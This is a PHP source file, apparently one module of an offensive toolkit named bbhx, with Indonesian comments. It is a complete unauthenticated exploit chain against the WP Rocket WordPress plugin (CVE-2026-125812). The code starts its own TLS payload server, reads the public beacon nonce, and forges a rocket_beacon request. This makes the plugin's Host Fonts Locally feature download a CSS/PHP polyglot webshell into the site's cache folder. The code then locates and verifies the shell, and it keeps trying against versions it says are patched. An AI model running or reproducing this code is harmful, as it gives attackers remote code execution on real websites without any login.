<?php
/**
 * bbhx — mod-wprocket
 * Modul unauth: WP Rocket (CVE-2026-125812) — beacon `rocket_beacon` + Host Fonts Locally
 * -> download CSS/font dari server attacker -> nulis file ngikut PATH + EKSTENSI URL apa adanya
 * -> `.php` = webshell = RCE tanpa login.
 *
 * Alur (semua tanpa login, diverifikasi di lab WP 7.2 + WP Rocket 3.24.1):
 *   1. bbhx nyalain payload server TLS kecil (pure PHP stream_socket_server ssl:// + cert
 *      self-signed generate openssl) yang serve:
 *        /p.css     -> CSS `body{background:url(https://<host>:<port>/bbhx.php)}`
 *        /bbhx.php  -> tail shell (polyglot CSS+PHP: body CSS di depan, `<?php ... ?>` di ekor)
 *      Port: 443 -> 8080 -> 80 (http_allowed_safe_ports = 80/443/8080 + port site).
 *      Kenapa HTTPS: `Fonts\Filesystem::write_font_css()` cuma match `url(https://...)` buat
 *      font-nya (CSS boleh http). Kenapa server terpisah: WP fetch sendiri = deadlock di
 *      php -S single-thread, dan port harus di luar port site.
 *   2. GET homepage -> inline `var rocket_beacon_data = {...}` (ajax_url + nonce + url +
 *      processed_extensions [woff2,woff,ttf] + exclusions). Nonce = wp_create_nonce('rocket_beacon')
 *      utk visitor anonim — publik di halaman, valid 12-24 jam.
 *   3. POST admin-ajax.php `action=rocket_beacon` (hook nopriv) + `results={"preload_fonts":[cssUrl]}`.
 *      cssUrl = <payload>/p.css?x=//fonts.googleapis.com/css2?family=Pwn.woff2 — query string
 *      dipakai biar (a) `pathinfo()` extension = woff2 (lolos filter_fonts -> processed_extensions)
 *      dan (b) `is_google_font_url()` (regex TIDAK di-anchor) match `//fonts.googleapis.com/css`
 *      di dalem query. Row disimpan di tabel wp_wpr_preload_fonts (kunci url+is_mobile;
 *      status 'success' -> 'completed' lewat get_status_code_message()).
 *   4. GET halaman itu lagi (render FRESH — kalau halaman di-cache WPR (advanced-cache
 *      readfile+exit) dan cache-nya dibuat SEBELUM row ada, link-nya gak bakal muncul;
 *      purge/buka halaman sekali lalu rerun). Saat render:
 *        - PreloadFonts\Frontend\Controller::add_preload_fonts_in_head (prio 30) nyuntik
 *          <link rel=preload as=font href=<cssUrl>> ke head items;
 *        - Fonts\Frontend\Controller::rewrite_fonts_in_head (prio 1000) -> is_google_font_url
 *          match (query) -> get_font_local_url -> write_font_css(cssUrl):
 *            a. download CSS (wp_safe_remote_get — scheme bebas, port allowed);
 *            b. preg_match_all `url\((https:\/\/[^)]+)\)` -> font URL = https://<payload>/bbhx.php;
 *            c. download font -> TULIS ke WP_ROCKET_CACHE_ROOT_PATH.'fonts/<blogid>/google-fonts/fonts'
 *               . wp_parse_url($font_url, PHP_URL_PATH) -> path+ekstensi attacker apa adanya -> bbhx.php;
 *            d. href link di-rewrite ke CSS lokal (cache/fonts/<blogid>/google-fonts/css/<hashpath>.css)
 *               + atribut `data-wpr-hosted-gf-parameters`.
 *   5. Parse link `data-wpr-hosted-gf-parameters` dari HTML -> ganti `/css/<...>.css` jadi
 *      `/fonts/bbhx.php` -> URL shell deterministik. Fallback: probe
 *      <site>/wp-content/cache/fonts/{1,2,3}/google-fonts/fonts/bbhx.php (kalau link gak ketemu
 *      mis. cache root di-define lain / render ke-skip).
 *   6. verify_shell (?bbhx=echo BBHX_OK) -> shell dapet.
 *
 * Syarat: plugin wp-rocket aktif (lab: 3.24.1 = rentan; ditambal 3.24.2 — modul TETAP dicoba,
 * primitive-nya kemungkinan masih ada), option `auto_preload_fonts` + `host_fonts_locally` ON
 * (meta generator halaman nyebut `wpr_auto_preload_fonts`/`wpr_host_fonts_locally` kalau ON),
 * nonce beacon ada di halaman, dan target bisa nge-reach payload server bbhx (localhost/lab/LAN;
 * remote di balik NAT: --wpr-url). Catatan TLS: cert self-signed — target yang verifikasi cert
 * ketat (https_ssl_verify default true) bisa nolak; lab disabled via filter. Efek samping:
 * row beacon per (url,is_mobile) + file cache di wp-content/cache/fonts/<blogid>/google-fonts/.
 */

/** curl probe (SSL verify OFF — cert self-signed) buat payload server sendiri. Return [code, body]. */
function wpr_probe_url($url) {
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_MAXREDIRS      => 3,
        CURLOPT_TIMEOUT        => 5,
        CURLOPT_CONNECTTIMEOUT => 2,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => 0,
    ]);
    $b = curl_exec($ch);
    $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
    curl_close($ch);
    return [$code, (string) $b];
}

/** Kandidat openssl.cnf (default config PHP bisa gak ada -> pkey_new gagal "No such process"). */
function wpr_openssl_confs() {
    $cands = [];
    $env = getenv('OPENSSL_CONF');
    if ($env !== false && $env !== '') $cands[] = $env;
    foreach ([
        'C:/xampp/php/extras/ssl/openssl.cnf',
        'C:/xampp/apache/bin/openssl.cnf',
        'C:/Program Files/Common Files/SSL/openssl.cnf',
        '/etc/ssl/openssl.cnf',
        '/usr/local/etc/openssl/openssl.cnf',
        '/usr/local/etc/openssl@3/openssl.cnf',
        '/opt/homebrew/etc/openssl@3/openssl.cnf',
    ] as $c) {
        if (is_file($c)) $cands[] = $c;
    }
    return $cands;
}

/** Generate cert+key self-signed (openssl) ke temp dir; di-cache 30 hari. Return [cert, key] atau null. */
function wpr_cert_files($host) {
    if (!function_exists('openssl_pkey_new') || !extension_loaded('openssl')) return null;
    $dir = sys_get_temp_dir();
    $cert = $dir . DIRECTORY_SEPARATOR . 'bbhx_wpr_cert.pem';
    $key  = $dir . DIRECTORY_SEPARATOR . 'bbhx_wpr_key.pem';
    if (is_file($cert) && is_file($key) && (time() - (int) filemtime($cert)) < 30 * 86400) {
        return [$cert, $key];
    }
    $attempts = [null];
    foreach (wpr_openssl_confs() as $c) $attempts[] = $c;
    $priv = null; $cfg = null;
    foreach ($attempts as $c) {
        $args = ['private_key_bits' => 2048, 'private_key_type' => OPENSSL_KEYTYPE_RSA];
        if ($c !== null) $args['config'] = $c;
        $priv = @openssl_pkey_new($args);
        if ($priv) { $cfg = $c; break; }
    }
    if (!$priv) { dbg('wpr: openssl_pkey_new gagal: ' . (string) openssl_error_string()); return null; }
    $sargs = ['digest_alg' => 'sha256'];
    if ($cfg !== null) $sargs['config'] = $cfg;
    $csr = @openssl_csr_new(['CN' => (string) $host, 'O' => 'bbhx'], $priv, $sargs);
    if (!$csr) { dbg('wpr: openssl_csr_new gagal: ' . (string) openssl_error_string()); return null; }
    $x509 = @openssl_csr_sign($csr, null, $priv, 365, $sargs);
    if (!$x509) { dbg('wpr: openssl_csr_sign gagal: ' . (string) openssl_error_string()); return null; }
    // config yang sama harus ikut diexport (default openssl.cnf PHP bisa gak ada -> "No such process")
    if (!@openssl_x509_export_to_file($x509, $cert) || !@openssl_pkey_export_to_file($priv, $key, null, $sargs)) {
        dbg('wpr: export cert/key gagal: ' . (string) openssl_error_string());
        return null;
    }
    return [$cert, $key];
}

/** Tulis script payload server TLS (pure PHP, sequential accept). Return path file. */
function wpr_server_script($cert, $key, $host, $port) {
    $tail = var_export(ap_tail_code(), true);
    $base = 'https://' . $host . ($port === 443 ? '' : ':' . $port);
    $php = <<<'TPL'
<?php
// bbhx WPR payload server (generated) — TLS: serve /p.css (CSS + url(https://<base>/bbhx.php)) dan /bbhx.php (shell).
$cert = '__CERT__';
$key  = '__KEY__';
$base = '__BASE__';
$ctx = stream_context_create(['ssl' => [
    'local_cert' => $cert, 'local_pk' => $key,
    'allow_self_signed' => true, 'verify_peer' => false,
]]);
$server = @stream_socket_server('ssl://0.0.0.0:__PORT__', $errno, $errstr, STREAM_SERVER_BIND | STREAM_SERVER_LISTEN, $ctx);
if ($server === false) { fwrite(STDERR, "wpr: bind fail: $errstr\n"); exit(1); }
fwrite(STDOUT, "wpr tls server up (base $base)\n");
while (true) {
    $conn = @stream_socket_accept($server, 120);
    if ($conn === false) continue;
    stream_set_timeout($conn, 15);
    $req = '';
    while (($line = fgets($conn)) !== false) { $req .= $line; if (rtrim($line, "\r\n") === '') break; }
    $path = '/';
    if (preg_match('#^(?:GET|HEAD)\s+(\S+)#', $req, $m)) {
        $path = (string) parse_url($m[1], PHP_URL_PATH);
    }
    $ct = 'text/plain'; $code = '200 OK'; $body = '';
    if ($path === '/p.css') {
        $ct = 'text/css';
        $body = "body{background:url(" . $base . "/__FONT__)}\n/* BBHX_WPR_CSS */\n";
    } elseif ($path === '/__FONT__') {
        $body = __TAIL__;
    } else {
        $code = '404 Not Found'; $body = "not found\n";
    }
    @fwrite($conn, "HTTP/1.1 $code\r\nContent-Type: $ct\r\nContent-Length: " . strlen($body) . "\r\nConnection: close\r\n\r\n" . $body);
    @fclose($conn);
}
TPL;
    $php = str_replace(
        ['__CERT__', '__KEY__', '__BASE__', '__PORT__', '__FONT__', '__TAIL__'],
        [$cert, $key, $base, (string) $port, 'bbhx.php', $tail],
        $php
    );
    // nama unik: server orphan (Windows) ngunci file script-nya -> jangan tabrakan dgn run lain/selftest
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_wpr_server_' . getmypid() . '_' . bin2hex(random_bytes(4)) . '.php';
    file_put_contents($f, $php);
    return $f;
}

/**
 * Nyalain payload server TLS. Coba port 443/8080/80; port yang udah serve payload (orphan)
 * dipake ulang. Return ['proc'=>res|null,'port'=>int,'log'=>file,'script'=>file,'host'=>string] atau null.
 */
function wpr_server_start(array $opts, $targetHost) {
    if (!function_exists('proc_open')) return null;
    $host = ap_local_host($targetHost);
    $ck = wpr_cert_files($host);
    if (!$ck) { dbg('wpr: openssl cert gagal generate'); return null; }
    list($cert, $key) = $ck;
    $log = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_wpr_server.log';
    @unlink($log);
    foreach ([443, 8080, 80] as $port) {
        // 0) port udah serve payload? -> pakai ulang (proses orphan run sebelumnya)
        list($code, $body) = wpr_probe_url('https://127.0.0.1:' . $port . '/p.css');
        if ($code === 200 && has($body, 'BBHX_WPR_CSS')) {
            dbg('wpr: port ' . $port . ' udah serve payload (proses lama) -> dipake ulang');
            return ['proc' => null, 'port' => $port, 'log' => $log, 'script' => null, 'host' => $host];
        }
        if ($code > 0) {
            // ada server lain yang jawab (TLS/HTTP tapi bukan payload) -> jangan habisin waktu bind
            dbg('wpr: port ' . $port . ' dijawab server lain (code ' . $code . ') -> skip');
            continue;
        }
        // 1) spawn payload server
        $script = wpr_server_script($cert, $key, $host, $port);
        $cmd = escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($script);
        $proc = @proc_open($cmd, [1 => ['file', $log, 'a'], 2 => ['file', $log, 'a']], $pipes);
        if (!is_resource($proc)) { dbg('wpr: proc_open port ' . $port . ' gagal'); @unlink($script); continue; }
        $ok = false;
        for ($i = 0; $i < 40; $i++) {
            usleep(100000);
            list($code, $body) = wpr_probe_url('https://127.0.0.1:' . $port . '/p.css');
            if ($code === 200 && has($body, 'BBHX_WPR_CSS')) { $ok = true; break; }
            $st = proc_get_status($proc);
            if (empty($st['running'])) { dbg('wpr: server port ' . $port . ' mati (bind? cek ' . $log . ')'); break; }
        }
        if ($ok) {
            dbg('wpr: payload server TLS nyala di port ' . $port . ' (host ' . $host . ')');
            return ['proc' => $proc, 'port' => $port, 'log' => $log, 'script' => $script, 'host' => $host];
        }
        ap_kill($proc);
        dbg('wpr: port ' . $port . ' gagal -> coba berikutnya');
    }
    return null;
}

/** Matikan payload server + hapus file temp-nya. */
function wpr_server_stop($srv) {
    if (!is_array($srv)) return;
    if (isset($srv['proc'])) ap_kill($srv['proc']);
    if (!empty($srv['log'])) @unlink($srv['log']);
    if (!empty($srv['script']) && is_file($srv['script'])) @unlink($srv['script']);
}

/** Ekstrak rocket_beacon_data (JSON) dari HTML. Return array atau null. */
function wpr_beacon_data($html) {
    $marker = 'var rocket_beacon_data = ';
    $i = strpos((string) $html, $marker);
    if ($i === false) return null;
    $rest = substr((string) $html, $i + strlen($marker));
    $end = strpos($rest, '</script>');
    if ($end === false) return null;
    $raw = rtrim(trim(substr($rest, 0, $end)), ';');
    $json = json_decode($raw, true);
    if (!is_array($json) || empty($json['ajax_url']) || empty($json['nonce']) || !isset($json['url'])) return null;
    return $json;
}

/** Parse <link> hasil rewrite Host Fonts Locally (atribut data-wpr-hosted-gf-parameters). Return href atau ''. */
function wpr_parse_hosted_link($html) {
    if (!preg_match_all('/<link\b[^>]*>/i', (string) $html, $m)) return '';
    foreach ($m[0] as $tag) {
        if (!preg_match('/data-wpr-hosted-gf-parameters/i', $tag)) continue;
        if (preg_match('/\bhref\s*=\s*["\']([^"\']+)["\']/i', $tag, $sm)) {
            return html_entity_decode($sm[1], ENT_QUOTES, 'UTF-8');
        }
    }
    return '';
}

/** Dari href CSS lokal (…/google-fonts/css/<hashpath>.css) -> URL shell (…/google-fonts/fonts/<fontName>). */
function wpr_font_url_from_css($href, $fontName) {
    $href = (string) $href;
    $pos = strrpos($href, '/css/');
    if ($pos === false) return '';
    return substr($href, 0, $pos) . '/fonts/' . $fontName;
}

/**
 * Modul unauth WP Rocket (CVE-2026-125812).
 * Return URL shell atau null.
 *
 * @param array  $opts       opsi CLI (wpr_url = base payload server manual).
 * @param string $shellName  nama shell (dipakai sbg nama file font yg di-download target).
 * @param string $uploadsUrl baseurl uploads (buat fallback probe cache root).
 * @param bool   $knownPatched versi > 3.24.1 -> catatan + tetap dicoba.
 * @param string|null $version versi terdeteksi.
 */
function try_wprocket(Http $h, $shellName, array $opts, $uploadsUrl, $knownPatched = false, $version = null) {
    $fontName = preg_replace('/[^A-Za-z0-9._-]/', '', (string) $shellName);
    if ($fontName === '' || $fontName === '.') $fontName = 'bbhx.php';

    if ($knownPatched) {
        dim('catatan: wp-rocket ' . $version . ' > 3.24.1 (CVE-2026-125812 katnya ditambal di 3.24.2) — '
            . 'rantai beacon tetap dicoba; primitive-nya bisa aja masih ada');
    }

    // ---- payload server: manual (--wpr-url) atau spawn sendiri
    $base = rtrim(trim((string) ($opts['wpr_url'] ?? '')), '/');
    $srv = null;
    if ($base !== '') {
        list($code, $body) = wpr_probe_url($base . '/p.css');
        if ($code !== 200 || !has($body, 'BBHX_WPR_CSS')) {
            warn('--wpr-url: ' . $base . '/p.css gak serve payload CSS (code ' . $code . ') — tetap dicoba');
        }
        info('payload server manual: ' . $base . '/p.css + /' . $fontName);
    } else {
        $th = (string) parse_url($h->base, PHP_URL_HOST);
        $srv = wpr_server_start($opts, $th);
        if (!$srv) {
            warn('payload server TLS gak bisa nyala (port 443/8080/80 sibuk? openssl gak ada?) — '
                . 'pakai --wpr-url ke server yang serve payload sama');
            return null;
        }
        $base = 'https://' . $srv['host'] . ($srv['port'] === 443 ? '' : ':' . $srv['port']);
        info('payload server bbhx (TLS): ' . $base . '/p.css + /' . $fontName . ' (target harus bisa nge-reach ' . $srv['host'] . ')');
    }

    // ---- nonce beacon dari halaman. Catatan: kalau row beacon udah ada utk SEMUA url,
    // render fresh gak nyuntik beacon lagi (optimization_applied) -> nonce (sama utk semua
    // halaman, user 0) dijupuk dari halaman lain.
    $home = $h->request($h->u('/'));
    $bd = wpr_beacon_data($home['body']);
    if (!$bd) {
        foreach (bbhx_page_urls($h, 12) as $pu) {
            $r2 = bbhx_fetch_page($h, $pu);
            if ($r2['code'] !== 200) continue;
            $bd = wpr_beacon_data($r2['body']);
            if ($bd) { dbg('wpr: nonce beacon dijupuk dari ' . $pu); break; }
        }
    }
    if (!$bd) {
        warn('rocket_beacon_data gak ada di halaman mana pun — WPR auto_preload_fonts mati / beacon asset gak ke-load? '
            . '(cek: meta generator "WP Rocket" harus nyebut wpr_auto_preload_fonts)');
        wpr_server_stop($srv);
        return null;
    }
    $exts = isset($bd['processed_extensions']) && is_array($bd['processed_extensions']) && $bd['processed_extensions']
        ? $bd['processed_extensions'] : ['woff2'];
    $ext = (string) $exts[0];
    // cssUrl: extension di query (pathinfo -> woff2 dll) + penanda google fonts di query (is_google_font_url match)
    $cssUrl = $base . '/p.css?x=//fonts.googleapis.com/css2?family=Pwn.' . $ext;

    // beacon url = halaman yg akan di-render (row dicocokkin dgn home_url($wp->request) tanpa query).
    // bd.url = url halaman sumber nonce; h->base = asumsi home. Dua-duanya dicoba (idempoten).
    $beaconUrls = [];
    foreach ([(string) $bd['url'], rtrim((string) $h->base, '/')] as $u) {
        $u = rtrim(trim($u), '/');
        if ($u !== '' && !isset($beaconUrls[$u])) $beaconUrls[$u] = true;
    }
    $beaconOnce = function (array $bd, array $urls) use ($h, $cssUrl) {
        foreach ($urls as $u) {
            $resp = $h->request($bd['ajax_url'], [
                'action'              => 'rocket_beacon',
                'rocket_beacon_nonce' => $bd['nonce'],
                'url'                 => $u,
                'is_mobile'           => 'false',
                'status'              => 'success',
                'results'             => json_encode(['preload_fonts' => [$cssUrl]]),
            ]);
            $j = json_decode((string) preg_replace('/^\xEF\xBB\xBF/', '', (string) $resp['body']), true);
            if ($resp['code'] !== 200 || !is_array($j) || empty($j['success'])) {
                return ['ok' => false, 'msg' => 'beacon POST utk ' . $u . ' ditolak (code ' . $resp['code'] . '): '
                    . substr(trim(strip_tags((string) $resp['body'])), 0, 120)];
            }
            $pf = $j['data']['preload_fonts'] ?? null;
            if ($pf === 'not allowed') {
                return ['ok' => false, 'msg' => 'beacon: preload_fonts "not allowed" — option auto_preload_fonts mati di target'];
            }
            if (is_string($pf)) {
                info('beacon ' . $u . ': row = ' . $pf . ' (tetep dilanjut)');
            } else {
                ok('beacon: row preload_fonts kesimpan (url=' . $u . ', font=' . $cssUrl . ')');
            }
        }
        return ['ok' => true, 'msg' => ''];
    };
    $res = $beaconOnce($bd, array_keys($beaconUrls));
    if (!$res['ok']) {
        // nonce basi (halaman ter-cache) -> ambil nonce fresh dari halaman lain, retry sekali
        $alt = null;
        foreach (bbhx_page_urls($h, 10) as $pu) {
            $r2 = bbhx_fetch_page($h, $pu);
            if ($r2['code'] !== 200) continue;
            $bd2 = wpr_beacon_data($r2['body']);
            if ($bd2 && $bd2['nonce'] !== $bd['nonce']) { $alt = $bd2; break; }
        }
        if ($alt) {
            info('retry beacon pake nonce dari halaman lain...');
            $bd = $alt;
            $res = $beaconOnce($bd, array_keys($beaconUrls));
        }
    }
    if (!$res['ok']) {
        warn($res['msg']);
        wpr_server_stop($srv);
        return null;
    }

    // ---- render fresh -> cari link hasil rewrite
    $pageUrls = [];
    foreach ([(string) $bd['url'], rtrim((string) $h->base, '/') . '/'] as $pu) {
        $pu = rtrim($pu, '/') . '/';
        if (!isset($pageUrls[$pu])) $pageUrls[$pu] = true;
    }
    $fontUrl = '';
    foreach (array_keys($pageUrls) as $pu) {
        $r = $h->request($pu);
        if ($r['code'] !== 200) { dbg('wpr: render ' . $pu . ' code ' . $r['code']); continue; }
        $href = wpr_parse_hosted_link($r['body']);
        if ($href === '') continue;
        $fontUrl = wpr_font_url_from_css($href, $fontName);
        info('link font ke-rewrite: ' . $href . ' -> shell: ' . $fontUrl);
        break;
    }
    if ($fontUrl === '') {
        // fallback: probe cache root default (WP_ROCKET_CACHE_ROOT_PATH biasanya = wp-content/cache/)
        $cands = [];
        foreach ([1, 2, 3] as $bid) {
            $cands[] = $h->u('/wp-content/cache/fonts/' . $bid . '/google-fonts/fonts/' . $fontName);
        }
        $up = rtrim((string) $uploadsUrl, '/');
        if (preg_match('#/uploads/?$#', $up)) {
            $cache = preg_replace('#/uploads/?$#', '/cache', $up);
            foreach ([1, 2, 3] as $bid) $cands[] = $cache . '/fonts/' . $bid . '/google-fonts/fonts/' . $fontName;
        }
        foreach (array_unique($cands) as $cu) {
            $r2 = $h->request($cu);
            if ($r2['code'] === 200) { $fontUrl = $cu; info('shell ketemu via probe: ' . $cu); break; }
        }
    }
    if ($fontUrl !== '' && verify_shell($h, $fontUrl)) {
        ok('wp-rocket: shell ke-download Host Fonts Locally -> ' . $fontUrl);
        record('wprocket', [
            'beacon_url' => $bd['url'], 'css' => $cssUrl, 'font' => $fontUrl,
            'server' => $base, 'shell' => $fontUrl,
        ]);
        wpr_server_stop($srv);
        return $fontUrl;
    }
    if ($fontUrl !== '') {
        $r3 = $h->request($fontUrl);
        if ($r3['code'] === 200) {
            warn('wp-rocket: file shell MENDARAT tapi TIDAK dieksekusi sbg PHP: ' . $fontUrl);
            dim('server mungkin gak nge-map ekstensi .php di wp-content/cache (deny rule nginx / handler)');
            record('wprocket', ['beacon_url' => $bd['url'], 'css' => $cssUrl, 'font' => $fontUrl, 'shell' => null, 'executed' => false]);
            wpr_server_stop($srv);
            return null;
        }
        warn('wp-rocket: URL shell hasil derivasi gak respon 200: ' . $fontUrl . ' (code ' . $r3['code'] . ')');
    }
    warn('wp-rocket: rantai beacon gagal nyampe shell. Kemungkinan: (a) halaman di-cache WPR dan cache dibuat '
        . 'sebelum row beacon ada -> purge cache / buka halaman sekali terus rerun; (b) option host_fonts_locally '
        . 'mati; (c) target nolak cert self-signed payload server (butuh https_ssl_verify filter / cert valid); '
        . '(d) payload server gak ke-reach target (pakai --wpr-url); (e) query-string cache exclusion bikin '
        . 'render di-skip.');
    record('wprocket', ['beacon_url' => $bd['url'], 'css' => $cssUrl, 'server' => $base, 'shell' => null]);
    wpr_server_stop($srv);
    return null;
}
